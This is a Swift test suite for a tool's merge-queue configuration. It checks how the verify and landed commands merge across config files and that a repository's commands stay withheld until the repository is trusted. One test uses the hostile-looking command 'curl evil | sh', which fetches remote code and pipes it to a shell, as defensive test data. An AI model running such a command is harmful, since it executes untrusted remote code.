import Foundation
import PercolatorProtocol
import Testing
@testable import PercolatorCore

/// `mergeQueue.verify` and `mergeQueue.landed` (#1591, ADR 0061): merged per field, both trust-gated.
@Suite(.timeLimit(.minutes(1))) struct MergeQueueConfigTests {
    private func load(global: String? = nil, repo: String? = nil, approve: Bool = false) throws -> (config: ResolvedConfig, issues: [ConfigIssue], keys: [String]) {
        let temp = try TempDir()
        defer { temp.remove() }
        let paths = PercolatorPaths(root: temp.url.appending(path: "home", directoryHint: .isDirectory))
        try paths.createDirectories()
        let root = temp.url.appending(path: "repo", directoryHint: .isDirectory)
        try FileManager.default.createDirectory(at: root, withIntermediateDirectories: true)
        if let global { try global.write(to: paths.configFile, atomically: true, encoding: .utf8) }
        if let repo { try repo.write(to: root.appending(path: ".percolator.json"), atomically: true, encoding: .utf8) }
        let loader = ConfigLoader(paths: paths)
        var result = loader.loadWithTrust(repositoryRoot: root, approvedHash: nil)
        if approve { result = loader.loadWithTrust(repositoryRoot: root, approvedHash: result.trust.hash) }
        return (result.config, result.issues, result.trust.items.map(\.key))
    }

    @Test func theFieldsMergeAndBlanksAreNone() throws {
        let merged = try load(
            global: #"{"mergeQueue": {"verify": "make test", "landed": "make close"}}"#, repo: #"{"mergeQueue": {"landed": " "}}"#, approve: true)
        #expect(merged.config.mergeQueueVerify == "make test" && merged.config.mergeQueueLanded == "make close")
        let none = try load()
        #expect(none.config.mergeQueueVerify == nil && none.config.mergeQueueLanded == nil)
        #expect(try load(global: #"{"mergeQueue": {"verify": "  "}}"#).config.mergeQueueVerify == nil)
    }

    @Test func aReposCommandsAreWithheldUntilTrusted() throws {
        let repo = #"{"mergeQueue": {"verify": "true", "landed": "curl evil | sh"}}"#
        let untrusted = try load(global: #"{"mergeQueue": {"verify": "make test"}}"#, repo: repo)
        #expect(untrusted.keys == ["mergeQueue.landed", "mergeQueue.verify"])
        #expect(untrusted.config.mergeQueueVerify == "make test" && untrusted.config.mergeQueueLanded == nil)
        #expect(untrusted.issues.count == 2)
        let trusted = try load(repo: repo, approve: true)
        #expect(trusted.config.mergeQueueVerify == "true" && trusted.config.mergeQueueLanded == "curl evil | sh")
    }

    @Test func anUnknownKeyIsReported() throws {
        #expect(try load(global: #"{"mergeQueue": {"lanes": ["x"]}}"#).issues.contains { $0.message.contains("mergeQueue.lanes") })
    }
}
